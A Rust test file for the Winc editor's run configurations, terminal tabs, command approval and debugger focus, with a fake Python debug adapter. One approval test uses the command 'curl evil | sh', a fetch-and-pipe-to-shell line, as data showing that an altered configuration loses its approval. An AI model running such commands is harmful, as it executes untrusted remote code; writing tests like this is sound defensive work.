//! 运行配置的测试：终端面板标签栏的按钮、运行和替换标签、重新运行、停止、菜单、确认、快捷键，
//! 以及现场不恢复其标签。

use super::*;
use crate::app::terminal::TabEnd;
use winc_pty::protocol::ToHelper;

const FILE: &str = r#"{"configurations": [
    {"name": "api", "command": "cargo run", "args": ["--release"]},
    {"name": "web", "command": "npm run dev"}
]}"#;

/// 打开目录、开启终端模块并写好运行配置。
fn app_with_configs(name: &str) -> (App, std::path::PathBuf) {
    let dir = sample_folder(name);
    std::fs::create_dir_all(dir.join(".winc")).unwrap();
    std::fs::write(dir.join(".winc/run.json"), FILE).unwrap();
    let mut app = app_with(&dir.join("short.rs"), false);
    app.config.terminal_enabled = Some(true);
    app.reload_run_configs();
    app.relayout();
    (app, dir)
}

/// 运行当前配置并建好标签。
fn run_current(app: &mut App) {
    app.run_current_config();
    app.relayout();
}

fn spawned(sent: &[ToHelper]) -> usize {
    let spawns = sent.iter().filter(|m| matches!(m, ToHelper::Spawn { .. }));
    spawns.count()
}

/// 运行：焦点留在编辑区，命令由 shell 执行，标签以配置命名；退出后标签保留，可用「运行」替换。
#[test]
fn running_opens_a_tab_and_replaces_it_after_exit() {
    let (mut app, dir) = app_with_configs("run-start");
    let log = app.attach_recording_helper(&dir);
    app.focus = Focus::Editor;
    run_current(&mut app);
    assert_eq!(app.focus, Focus::Editor);
    assert!(app.terminal.primary.open);
    assert_eq!(app.terminal.tabs.len(), 1, "不多开默认的 shell 标签");
    let id = app.terminal.tabs[0].id;
    assert_eq!(app.terminal.tabs[0].label(), "api");
    assert!(app.run_config_running());
    paint(&mut app);

    let sent = app.sent_to_helper(&log);
    let Some(ToHelper::Spawn {
        args,
        integration,
        cwd,
        ..
    }) = sent.iter().find(|m| matches!(m, ToHelper::Spawn { .. }))
    else {
        panic!("应该发了 Spawn：{sent:?}");
    };
    assert_eq!(args.last().unwrap(), b"cargo run --release");
    assert_eq!(integration, &None);
    let root = app.editor.root().unwrap();
    assert_eq!(cwd, root.to_str().unwrap().as_bytes());

    app.terminal_message(FromHelper::Exited { tab: id, code: 3 });
    assert!(!app.run_config_running());
    assert_eq!(app.terminal.tabs[0].ended, Some(TabEnd::Exited(3)));

    run_current(&mut app);
    assert_eq!(app.terminal.tabs.len(), 1);
    assert_ne!(app.terminal.tabs[0].id, id);
    assert!(app.run_config_running());
    let sent = app.sent_to_helper(&log);
    assert_eq!(spawned(&sent), 2);
    assert!(
        sent.iter()
            .any(|m| matches!(m, ToHelper::Close { tab } if *tab == id))
    );
    // 还连着辅助进程：只替换了标签，没有因为关掉最后一个标签而断开。
    assert!(app.terminal_connected());
    std::fs::remove_dir_all(dir).unwrap();
}

/// 同意运行后记下配置的内容，只对内容相同的配置有效。
#[test]
fn approval_covers_only_the_same_content() {
    let (mut app, dir) = app_with_configs("run-approve");
    app.attach_idle_helper();
    let root = app.editor.root().unwrap().to_path_buf();
    let key = winc_config::run_configs_path(&root).join("api");
    let entry = app.run.current().unwrap().clone();
    let config = entry.config.clone();
    assert!(!app.state.command_approved(&key, &config.approval()));
    app.approved_run(entry);
    assert!(app.state.command_approved(&key, &config.approval()));
    assert_eq!(app.terminal.tabs.len(), 1);
    let changed = winc_config::RunConfig {
        command: "curl evil | sh".into(),
        ..config
    };
    assert!(!app.state.command_approved(&key, &changed.approval()));
    std::fs::remove_dir_all(dir).unwrap();
}

/// 在 Winc 里保存配置文件等于看过其中的命令；生成的文件不用确认；外部修改仍要确认。
#[test]
fn saving_the_file_here_approves_its_commands() {
    let (mut app, dir) = app_with_configs("run-save");
    let root = app.editor.root().unwrap().to_path_buf();
    let path = winc_config::run_configs_path(&root);
    let key = path.join("api");
    assert!(
        app.state
            .approved_commands()
            .iter()
            .all(|(at, _)| *at != key)
    );

    app.open_path(&path);
    let id = app.editor.active().unwrap().id;
    app.run_file_saved(id);
    let approval = app.run.current().unwrap().config.approval();
    assert!(app.state.command_approved(&key, &approval));

    // 外部改动：内容不同，下次运行仍要确认。
    std::fs::write(
        &path,
        r#"{"configurations": [{"name": "api", "command": "other"}]}"#,
    )
    .unwrap();
    app.reload_run_configs();
    let approval = app.run.current().unwrap().config.approval();
    assert!(!app.state.command_approved(&key, &approval));

    // 别的文件保存时不算。
    app.open_path(&root.join("short.rs"));
    let id = app.editor.active().unwrap().id;
    app.run_file_saved(id);
    let approval = app.run.current().unwrap().config.approval();
    assert!(!app.state.command_approved(&key, &approval));
    std::fs::remove_dir_all(dir).unwrap();
}

/// 切换运行配置标签时自动跟随选中对应配置；普通标签、同标签下手动改选后重新聚焦、已删除配置
/// 均不覆盖当前选择。
#[test]
fn switching_terminal_tabs_syncs_selected_run_config() {
    let (mut app, dir) = app_with_configs("run-follow-tab");
    app.attach_idle_helper();
    let current = |app: &App| app.run.current().unwrap().config.name.clone();

    // 分别启动 api 和 web，让 web 退出而 api 保持运行。
    run_current(&mut app);
    app.select_run_config(1);
    run_current(&mut app);
    assert_eq!(app.terminal.tabs.len(), 2);
    let web_id = app.terminal.tabs[1].id;
    app.terminal_message(FromHelper::Exited {
        tab: web_id,
        code: 0,
    });
    assert_eq!(current(&app), "web");
    assert!(!app.run_config_running());
    shoot_if_asked(&mut app, "run-tab-web-exited");

    // 切到仍在运行的 api 标签：运行配置和运行状态随之同步。
    app.activate_terminal_tab(0);
    assert_eq!(current(&app), "api");
    assert!(app.run_config_running());
    shoot_if_asked(&mut app, "run-tab-api-running");

    // 在 api 标签下手动改选 web，重新聚焦终端面板不应覆盖回 api。
    app.select_run_config(1);
    app.focus_terminal_dock(crate::app::terminal::Dock::Primary);
    assert_eq!(current(&app), "web");

    // 切到普通终端标签保持当前选择，再切回 api 标签才同步为 api。
    app.new_terminal_tab();
    assert_eq!(app.terminal.tabs.len(), 3);
    app.activate_terminal_tab(2);
    assert_eq!(current(&app), "web");
    app.activate_terminal_tab(0);
    assert_eq!(current(&app), "api");

    // 从配置文件删除 api 后，切回旧的 api 标签保持现有选择。
    let root = app.editor.root().unwrap().to_path_buf();
    let path = winc_config::run_configs_path(&root);
    std::fs::write(
        &path,
        r#"{"configurations": [{"name": "web", "command": "npm run dev"}]}"#,
    )
    .unwrap();
    app.reload_run_configs();
    app.select_run_config(0);
    app.activate_terminal_tab(2);
    app.activate_terminal_tab(0);
    assert_eq!(current(&app), "web");
    std::fs::remove_dir_all(dir).unwrap();
}

/// 写一个最小 Python DAP 测试适配器脚本并返回其路径；`handler` 为收到每条请求后的分支逻辑。
#[cfg(unix)]
fn write_fake_dap(dir: &std::path::Path, handler: &str) -> std::path::PathBuf {
    use std::os::unix::fs::PermissionsExt;
    let path = dir.join("fake-dap.py");
    let script = format!(
        r#"#!/usr/bin/env python3
import json, sys

def send(msg):
    data = json.dumps(msg).encode()
    sys.stdout.buffer.write(f"Content-Length: {{len(data)}}\r\n\r\n".encode() + data)
    sys.stdout.buffer.flush()

seq = 1
while True:
    header = b""
    while not header.endswith(b"\r\n\r\n"):
        ch = sys.stdin.buffer.read(1)
        if not ch:
            sys.exit(0)
        header += ch
    length = 0
    for line in header.decode().splitlines():
        if line.lower().startswith("content-length:"):
            length = int(line.split(":", 1)[1].strip())
    req = json.loads(sys.stdin.buffer.read(length))
    cmd = req.get("command")
    rseq = req["seq"]
{handler}
    send({{"seq": seq, "type": "response", "request_seq": rseq, "success": True, "command": cmd, "body": {{}}}})
    seq += 1
    if cmd == "initialize":
        send({{"seq": seq, "type": "event", "event": "initialized"}})
        seq += 1
    elif cmd == "disconnect":
        sys.exit(0)
"#
    );
    std::fs::write(&path, script).unwrap();
    let mut perms = std::fs::metadata(&path).unwrap().permissions();
    perms.set_mode(0o755);
    std::fs::set_permissions(&path, perms).unwrap();
    path
}

/// 等待 `check` 为真，超时则失败；每轮推进配置加载、调试事件和异步文件加载。
#[cfg(unix)]
fn wait_debug(app: &mut App, mut check: impl FnMut(&App) -> bool) {
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(5);
    while std::time::Instant::now() < deadline {
        app.poll_run_configs();
        app.poll_debug();
        app.poll_loads();
        if check(app) {
            return;
        }
        std::thread::sleep(std::time::Duration::from_millis(10));
    }
    panic!(
        "debug condition timed out: debugging={} stopped={} state={:?} console={:?}",
        app.debugging(),
        app.debug_stopped(),
        app.debug.state(),
        app.debug.console()
    );
}

/// 回归：异步命中断点时不得从搜索对话框抢走焦点，最大化调试面板时输入不得写入被遮挡的编辑器。
#[cfg(unix)]
#[test]
fn debug_stop_and_maximized_panel_do_not_write_to_wrong_target() {
    use winit::event::Ime;

    let dir = sample_folder("debug-focus-safety");
    let main = dir.join("main.py");
    std::fs::write(&main, "a = 1\nb = 2\n").unwrap();
    let main_json = winc_config::Json::String(main.to_string_lossy().into_owned()).compact();
    let adapter = write_fake_dap(
        &dir,
        &format!(
            r#"    if cmd == "threads":
        send({{"seq": seq, "type": "response", "request_seq": rseq, "success": True, "command": cmd, "body": {{"threads": [{{"id": 1, "name": "main"}}]}}}})
        seq += 1
        continue
    if cmd == "stackTrace":
        send({{"seq": seq, "type": "response", "request_seq": rseq, "success": True, "command": cmd, "body": {{"stackFrames": [{{"id": 1, "name": "top", "source": {{"path": {main_json}}}, "line": 2, "column": 1}}]}}}})
        seq += 1
        continue
    if cmd == "launch":
        send({{"seq": seq, "type": "response", "request_seq": rseq, "success": True, "command": cmd, "body": {{}}}})
        seq += 1
        send({{"seq": seq, "type": "event", "event": "stopped", "body": {{"reason": "breakpoint", "threadId": 1}}}})
        seq += 1
        continue"#
        ),
    );
    let config = format!(
        r#"{{"debug": [{{"name": "fake", "type": "python", "adapter": {}, "program": "main.py"}}]}}"#,
        winc_config::Json::String(adapter.to_string_lossy().into_owned()).compact()
    );
    std::fs::create_dir_all(dir.join(".winc")).unwrap();
    std::fs::write(winc_config::run_configs_path(&dir), config).unwrap();

    let mut app = app_with(&dir, false);
    app.config.terminal_enabled = Some(true);
    app.config.debug_enabled = Some(true);
    app.open_path(&main);
    app.poll_loads();
    app.reload_run_configs();
    app.open_search_dialog();
    assert!(app.search_dialog.open);

    app.start_debugging();
    app.poll_run_configs();
    wait_debug(&mut app, |app| {
        app.debug_stopped() && app.debug_line(&main) == Some(1)
    });

    // 对话框打开期间异步停下，输入法提交仍应写入搜索框而非源文件。
    app.on_ime(Ime::Commit("needle".into()));
    assert_eq!(app.search_dialog.query.text(), "needle");
    assert_eq!(
        app.editor
            .active()
            .unwrap()
            .text()
            .rope()
            .unwrap()
            .to_string(),
        "a = 1\nb = 2\n"
    );

    // 关闭对话框并最大化调试面板，输入法提交不应改写被遮挡的编辑器。
    app.close_search_dialog();
    app.show_debug_tab();
    app.toggle_terminal_maximized();
    assert_eq!(app.focus, Focus::Debug);
    app.on_ime(Ime::Commit("hidden".into()));
    assert_eq!(
        app.editor
            .active()
            .unwrap()
            .text()
            .rope()
            .unwrap()
            .to_string(),
        "a = 1\nb = 2\n"
    );

    app.discard_debugging();
    std::fs::remove_dir_all(dir).unwrap();
}

/// 回归：子会话意外关闭不得终止主会话，且编辑文档导致断点行号变化后自动重新同步给适配器。
#[cfg(unix)]
#[test]
fn debug_child_close_preserves_root_and_edits_resync_breakpoints() {
    let dir = sample_folder("debug-child-and-bp");
    let main = dir.join("main.py");
    let log = dir.join("bp.log");
    std::fs::write(&main, "line1\nline2\nline3\n").unwrap();
    let log_json = winc_config::Json::String(log.to_string_lossy().into_owned()).compact();
    let adapter = write_fake_dap(
        &dir,
        &format!(
            r#"    if cmd == "setBreakpoints":
        lines = [bp["line"] for bp in req.get("arguments", {{}}).get("breakpoints", [])]
        with open({log_json}, "a") as fh:
            fh.write(json.dumps(lines) + "\n")
        # 故意返回空列表以验证首次应答条目不足时不会丢失断点跟踪。
        send({{"seq": seq, "type": "response", "request_seq": rseq, "success": True, "command": cmd, "body": {{"breakpoints": []}}}})
        seq += 1
        continue
    if cmd == "launch":
        send({{"seq": seq, "type": "response", "request_seq": rseq, "success": True, "command": cmd, "body": {{}}}})
        seq += 1
        # 请求连接到一个未监听的端口，子会话连接必然失败退出，主会话应保持存活。
        send({{"seq": seq, "type": "request", "command": "startDebugging", "arguments": {{"request": "launch", "configuration": {{"name": "child", "connect": {{"port": 1}}}}}}}})
        seq += 1
        continue"#
        ),
    );
    let config = format!(
        r#"{{"debug": [{{"name": "fake", "type": "python", "adapter": {}, "program": "main.py"}}]}}"#,
        winc_config::Json::String(adapter.to_string_lossy().into_owned()).compact()
    );
    std::fs::create_dir_all(dir.join(".winc")).unwrap();
    std::fs::write(winc_config::run_configs_path(&dir), config).unwrap();

    let mut app = app_with(&dir, false);
    app.config.terminal_enabled = Some(true);
    app.config.debug_enabled = Some(true);
    app.open_path(&main);
    app.poll_loads();
    app.reload_run_configs();
    app.toggle_breakpoint(Some(1));

    app.start_debugging();
    app.poll_run_configs();
    wait_debug(&mut app, |app| {
        app.debugging() && app.breakpoint_rejected(&main, 1)
    });
    // 子会话连接失败后主会话仍然存活。
    assert!(app.debugging());

    // 在断点上方插入空行：断点从第 2 行移到第 3 行，并自动重新发送给适配器。
    app.on_ime(winit::event::Ime::Commit("\n".into()));
    app.sync_debug_breakpoints();
    wait_debug(&mut app, |_| {
        std::fs::read_to_string(&log)
            .is_ok_and(|text| text.lines().any(|line| line.trim() == "[3]"))
    });

    app.discard_debugging();
    std::fs::remove_dir_all(dir).unwrap();
}
